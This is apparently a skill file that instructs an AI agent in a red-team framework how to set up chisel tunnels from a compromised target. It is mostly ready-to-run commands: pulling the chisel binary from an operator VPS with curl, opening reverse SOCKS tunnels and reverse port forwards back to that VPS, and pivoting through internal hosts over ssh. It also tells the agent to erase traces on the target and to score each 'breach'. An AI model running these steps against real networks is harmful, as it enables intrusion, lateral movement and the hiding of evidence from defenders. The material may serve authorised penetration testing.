---
name: chisel-tunnel
description: "chisel tunnels: multiplexed tunnels wrapped in HTTP/WebSocket, the easiest way through egress restrictions and reverse proxies"
whenToUse: When suo5 does not apply (non-WebShell entry), the target can only emit HTTP, or you need port forwarding / a stable SOCKS
role: internal
enabled: true
---

# chisel (HTTP tunnel / port forwarding)

> **Load the VPS configuration first**: every `$REDTEAM_VPS_HOST` / `$VPS_USER` in this skill comes from the local configuration,
> written into `$DSH_HOME/.env` on first run by `bash $DSH_HOME/redteam/setup.sh`. Source it once before each command:
> ```bash
> set -a; . "$DSH_HOME/.env" 2>/dev/null || . "$HOME/.dsh/.env"; set +a
> VPS_USER="${REDTEAM_VPS_USER:-ubuntu}"; VPS="$REDTEAM_VPS_HOST"
> ```
> If it was never configured, run `setup.sh` once (skill `redteam-setup`); it also verifies SSH connectivity and the payload service.

`chisel` wraps TCP traffic inside **HTTP/WebSocket**, so it is **the easiest thing to get through egress policies and reverse proxies that only allow 80/443**.
Its division of labour with suo5:

| | suo5 | chisel |
| --- | --- | --- |
| Entry prerequisite | **Must have a WebShell** (HTTP channel) | **Only needs command execution** (anything that can run a binary) |
| Transport | HTTP long connection (disguised as a normal request) | HTTP/WebSocket (upgrade) |
| Strength | Getting into the internal network from a web entry, reusable by the user | Getting into the internal network from a shell/RCE entry; flexible port forwarding |
| Noise | Low (looks like ordinary web requests) | Low-medium (WebSocket characteristics are a bit more obvious) |

**Selection rule**: have a WebShell → prefer `suo5-tunnel`; only command execution/RCE, or you need precise port forwarding → use chisel.

## Local binaries

| File | Path |
| --- | --- |
| chisel (Linux amd64, the same binary is server and client) | `$DSH_HOME/redteam/toolkit/chisel/chisel` (v1.12.0) |

Already synced to the VPS payload directory: `http://$REDTEAM_VPS_HOST:9100/` (the target can pull it directly with `curl`).

## 1. Reverse SOCKS (most common: the target dials us)

```bash
# 1) Start the server on our VPS (run it in tmux so an SSH disconnect does not kill it)
tmux new -s chisel
$DSH_HOME/redteam/toolkit/chisel/chisel server -p 9443 --reverse --socks5
#    --reverse  let clients register reverse tunnels
#    --socks5   enable the built-in SOCKS5 (that port becomes usable once a client connects)
#    Optional hardening: --auth user:pass   add authentication so port scanners cannot freeload
#    Optional disguise: --backend http://127.0.0.1:80  forward web traffic to a local site

# 2) Start the client on the target side (through the existing RCE/command-execution point; get the binary up there first)
curl -s http://$REDTEAM_VPS_HOST:9100/chisel -o /tmp/c && chmod +x /tmp/c
/tmp/c client $REDTEAM_VPS_HOST:9443 R:socks
#    R:socks = reverse SOCKS; once connected, port 1080 on the VPS is the internal-network SOCKS5 entry

# 3) Reach the internal network from your machine through the VPS's SOCKS
proxychains4 -f runs/proxychains-1080.conf curl -s http://10.0.0.5/
#    runs/proxychains-1080.conf contains: socks5 $REDTEAM_VPS_HOST 1080
#    ⛔ Do not edit the system /etc/proxychains4.conf, point -f at the temporary config under runs/
```

## 2. Reverse port forwarding (expose an internal port)

```bash
# Target side: map internal 10.0.0.5:3389 to port 13389 on the VPS
/tmp/c client $REDTEAM_VPS_HOST:9443 R:13389:10.0.0.5:3389
# Your machine: connecting to VPS:13389 is the internal 3389
rdesktop $REDTEAM_VPS_HOST:13389
```

## 3. Forward SOCKS (the target can reach us directly, but we want to dial into its internal network)

```bash
# Start the server on the target side
/tmp/c server -p 9443 --socks5
# We start a client to do local forwarding
chisel client <target>:9443 1080:socks
# Afterwards point proxychains at 127.0.0.1:1080
```

## 4. Multi-hop / chaining

```bash
# With an existing A tunnel (suo5 → 127.0.0.1:1080), start another chisel on internal host B through A
proxychains4 -f runs/proxychains-1080.conf \
  ssh user@10.0.0.6 "curl -s http://$REDTEAM_VPS_HOST:9100/chisel -o /tmp/c && chmod +x /tmp/c && nohup /tmp/c client $REDTEAM_VPS_HOST:9443 R:socks2 &"
# Expand reachable scope hop by hop, and register the tunnel and reachable subnet at every hop
```

## 5. Discipline and self-preservation

1. **Must run under tmux / nohup**: the tunnel dies with the session (`nohup ... &` or `tmux`).
2. **Add authentication on the server**: a chisel server on a public VPS will get port-scanned; add `--auth user:pass` and `pkill` it when done.
3. **Port choice**: do not use 80/443 (possibly taken by other services on the VPS); use high ports such as 9443/8443;
   **the VPS security group must allow them**.
4. **Clean up traces and files on the target side**: `/tmp/c` can be deleted when done; do not leave the binary at an obviously distinctive path.
5. **Do not pass off a proxy on your own VPS as a "breach"**: the tunnel's `entry_kind` must state the target-side end (see below).

## 6. Output and recording (mandatory)

1. **Register the tunnel with `redteam_tunnel_add`**, filling in every field:
   - `kind`: `chisel`;
   - `listen`: **the listen address the user can actually use** (e.g. `$REDTEAM_VPS_HOST:1080` or `127.0.0.1:1080`);
   - `entry`: the target-side entry (e.g. `/tmp/c client on 10.0.0.6 → VPS:9443`);
   - `reach`: **reachable subnet** (e.g. `10.0.0.0/24`, measured, not guessed);
   - `entry_kind`: **must be `target-outbound`** (target calls back/the chisel client runs on the target) or
     `target-http` (through the target's WebShell), `target-agent` (through a process already controlled on the target);
     ⛔ opening a proxy only on your own VPS is `self-only` — **it will be marked "not a breach"**;
   - `command`: the full verbatim commands (both the server and the client segments).
2. **Measure connectivity**: `curl --socks5-hostname <listen> http://<TARGET>/` or `proxychains4 -f ... curl ...`;
   the tunnel only counts once it works; then write the status back with `redteam_session_check`.
3. **Scoring**: the tunnel reaches the internal network → `redteam_score_hit` (`boundary`, with evidence "tunnel address | reachable subnet | internal target actually reached");
   lateral movement to other hosts through it → `server-host`.
4. **Deliver to the user**: give a copy-paste-ready configuration — `socks5://<listen>` (or how to map it to the user's machine with `ssh -D` / frp),
   state the listen address and port, and explain that this tunnel crosses the target's boundary.
5. `redteam_chain_add` for every key action (`stage_code=boundary-logical`), with `tool` holding the verbatim command and `result` a summary of the output.
